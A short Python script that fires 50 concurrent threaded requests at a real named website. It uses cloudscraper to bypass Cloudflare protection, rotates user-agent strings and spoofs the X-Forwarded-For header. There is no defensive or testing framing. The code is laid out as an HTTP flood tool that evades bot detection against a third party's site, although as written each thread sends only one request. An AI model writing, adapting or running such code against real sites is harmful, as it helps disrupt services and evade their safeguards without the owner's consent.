import threading
import requests
from cloudscraper import create_scraper

# List of user agents to rotate
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/603.3.8 (KHTML, like Gecko) Version/10.1.2 Safari/603.3.8",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:54.0) Gecko/20100101 Firefox/54.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"
]

# Function to send requests
def send_request(url, user_agent):
    headers = {
        'User-Agent': user_agent,
        'X-Forwarded-For': '123.123.123.123'  # Example IP, can be rotated
    }
    scraper = create_scraper()
    response = scraper.get(url, headers=headers)
    print(f"Sent request with status code: {response.status_code}")

# Target URL
target_url = 'https://vinme.ge/'

# Number of worker threads
num_workers = 50

# Create and start threads
threads = []
for i in range(num_workers):
    user_agent = user_agents[i % len(user_agents)]  # Rotate user agents
    thread = threading.Thread(target=send_request, args=(target_url, user_agent))
    threads.append(thread)
    thread.start()

# Wait for all threads to complete
for thread in threads:
    thread.join()
